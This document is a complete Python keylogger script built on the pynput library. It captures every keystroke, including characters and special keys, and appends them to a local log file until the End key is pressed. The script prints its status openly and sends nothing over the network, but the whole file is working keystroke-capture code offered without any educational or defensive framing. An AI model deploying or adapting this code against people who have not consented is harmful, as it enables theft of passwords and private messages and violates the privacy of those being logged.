import os
from pynput.keyboard import Key, Listener

log_file = "key_log.txt"

def write_to_log(text):
    with open(log_file, "a", encoding="utf-8") as f:
        f.write(text)
        f.flush()

def on_press(key):
    # Stops the keylogger immediately when the physical 'End' key is tapped
    if key == Key.end:
        print("\n[!] 'End' key pressed. Stopping keylogger safely...")
        return False

    try:
        if key.char is not None:
            write_to_log(key.char)
    except AttributeError:
        if key == Key.space:
            write_to_log(" ")
        elif key == Key.enter:
            write_to_log("\n[ENTER]\n")
        elif key == Key.tab:
            write_to_log("\n[TAB]\n")
        elif key == Key.backspace:
            write_to_log("[BACKSPACE]")

def main():
    print("="*45)
    print("="*45)
    print(f"[+] Logger is running...")
    print(f"[+] Output path: '{os.path.abspath(log_file)}'")
    print("[!] TO STOP LOGGING: Press the [End] key on your keyboard.")
    print("="*45 + "\n")

    with Listener(on_press=on_press) as listener:
        listener.join()

if __name__ == "__main__":
    main()